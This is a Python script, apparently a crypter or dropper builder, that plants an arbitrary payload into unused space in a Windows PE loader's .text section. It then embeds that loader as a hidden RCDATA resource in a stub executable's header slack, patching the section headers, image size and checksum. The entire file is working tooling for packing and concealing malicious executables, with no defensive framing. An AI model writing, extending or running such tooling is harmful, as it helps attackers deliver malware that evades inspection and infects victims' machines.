#!/usr/bin/env python3
"""plant payload into loader .text operands, wrap into stub RCDATA"""
import struct, sys, os, subprocess, tempfile

MARK = b"PVKI"
WRES = r"C:\msys64\mingw64\bin\windres.exe"

def u32(b,o): return struct.unpack_from("<I", b, o)[0]
def p32(v): return struct.pack("<I", v)

def pe_off(img):
    o = u32(img, 0x3C)
    assert img[o:o+4] == b"PE\0\0", "not PE"
    return o

def hdrs(img):
    o = pe_off(img)
    ns = struct.unpack_from("<H", img, o+6)[0]
    osz = struct.unpack_from("<H", img, o+20)[0]
    return o, ns, osz, o+24+osz

def sec(img, name):
    o, ns, osz, t = hdrs(img)
    if t + 40*ns + 40 > len(img): raise ValueError("no room for new section hdr")
    for i in range(ns):
        h = t + 40*i
        if img[h:h+8].rstrip(b"\0") == name:
            return h, dict(vsize=u32(img,h+8), vaddr=u32(img,h+12),
                           rawsz=u32(img,h+16), raw=u32(img,h+20), ch=u32(img,h+36))
    raise SystemExit("[-] section %s missing" % name)

def free_run(img, start, size, need):
    i, end = start, start+size-need
    while i < end:
        if img[i] == 0:
            n = 0
            while i+n < end and img[i+n] == 0: n += 1
            if n >= need: return i
            i += n
        else:
            i += 1
    return None

def plant(loader, payload):
    """drop the payload into .text's reserved stash area (no section resizing)"""
    blob = MARK + p32(len(payload)) + payload
    img = bytearray(loader)

    o, ns, osz, t = hdrs(img)
    h, s = sec(img, b".text")
    raw, vs, sz = s["raw"], s["vsize"], s["rawsz"]

    # first long zero run after the real code, inside .text
    need = len(blob)
    off, i = None, raw + 8192
    limit = raw + min(vs, sz)
    while i + need <= limit:
        if img[i] == 0:
            j = i
            while j < limit and img[j] == 0: j += 1
            if j - i >= need: off = i; break
            i = j
        else:
            i += 1
    if off is None:
        raise SystemExit("[-] payload does not fit .text stash (need %d)" % need)

    off = (off + 15) & ~15
    img[off:off+need] = blob
    struct.pack_into("<I", img, h+8, max(vs, off - raw + need))
    o2 = pe_off(img)
    top = max(u32(img, t+40*k+12) + u32(img, t+40*k+8) for k in range(ns))
    struct.pack_into("<I", img, o2+24+56, (top + 4095) & ~4095)
    return bytes(img), off

def build_rsrc(data_len, res_id=1):
    """dir(type)->dir(id)->dir(lang)->data entry; RVAs patched by caller"""
    def hdr(n): return struct.pack("<IIHHHH", 0, 0, 4, 0, n, n)
    def ent(i, o): return struct.pack("<I", i) + struct.pack("<I", o)

    d0, d1, d2 = 0, 24, 48
    de = 72
    total = de + 16
    b = bytearray(total)
    struct.pack_into("<IIHHHH", b, d0, 0, 0, 4, 0, 1, 1)
    struct.pack_into("<II", b, d0+16, 10, 0x80000000 | d1)
    struct.pack_into("<IIHHHH", b, d1, 0, 0, 4, 0, 1, 1)
    struct.pack_into("<II", b, d1+16, 0x80000000 | res_id, 0x80000000 | d2)
    struct.pack_into("<IIHHHH", b, d2, 0, 0, 4, 0, 1, 1)
    struct.pack_into("<II", b, d2+16, 0x409, de)
    struct.pack_into("<IIII", b, de, 0, data_len, 0, 0)
    (hdr, ent)
    return bytes(b), total

def embed(stub, payload_blob):
    """place .rsrc inside the header slack (no shifting of any raw data)"""
    img = bytearray(stub)
    o, ns, osz, t = hdrs(img)

    tree, hdr_size = build_rsrc(len(payload_blob))
    first_raw = min(u32(img, t+40*i+20) for i in range(ns) if u32(img, t+40*i+16))
    hs  = u32(img, o+24+60)
    sal = u32(img, o+24+32)
    fal = u32(img, o+24+36)
    vad_end = max(u32(img, t+40*i+12) + u32(img, t+40*i+8) for i in range(ns))

    body = bytearray(tree) + payload_blob
    total = len(body)
    nva = (vad_end + sal - 1) & ~(sal - 1)
    struct.pack_into("<I", body, 72, nva + hdr_size)

    tbl_end = t + 40*ns
    need = tbl_end + 40
    if need > first_raw:
        raise SystemExit("[-] no room for a section header")

    if len(img) < hs + total + 64:
        img += b"\x00" * (hs + total + 64 - len(img))
    img[hs:hs+total] = bytes(body)

    # build the header field by field (name | vsize | vaddr | rawsize | rawptr | ... | chars)
    h = bytearray(40)
    h[0:8] = b".rsrc\x00\x00\x00"
    struct.pack_into("<III", h, 8, total, nva, total)   # vsize, vaddr, rawsize
    struct.pack_into("<I",  h, 20, hs)                  # rawptr
    struct.pack_into("<I",  h, 36, 0x40000040)          # RW initialized data
    img[tbl_end:tbl_end+40] = h

    struct.pack_into("<H",  img, o+6, ns+1)
    struct.pack_into("<II", img, o+24+112, nva, total)  # data dir: resources
    # SizeOfHeaders stays as-is: .rsrc is written at that exact offset
    (fal)
    struct.pack_into("<I",  img, o+24+56, max(u32(img, o+24+56), nva + total))
    struct.pack_into("<I",  img, o+24+64, 0)            # clear checksum
    return bytes(img), hs

def main():
    loader_p, payload_p, stub_p, out_p = sys.argv[1:5]
    loader = open(loader_p,"rb").read()
    payload = open(payload_p,"rb").read()
    stub = open(stub_p,"rb").read()

    stamped, at = plant(loader, payload)
    print("[+] payload %d B planted in loader .text @0x%x" % (len(payload), at))

    final, at_rsrc = embed(stub, stamped)   # stamped loader -> .rsrc inside headers
    open(out_p,"wb").write(final)
    print("[+] %s (%d B)" % (out_p, len(final)))

if __name__ == "__main__":
    main()
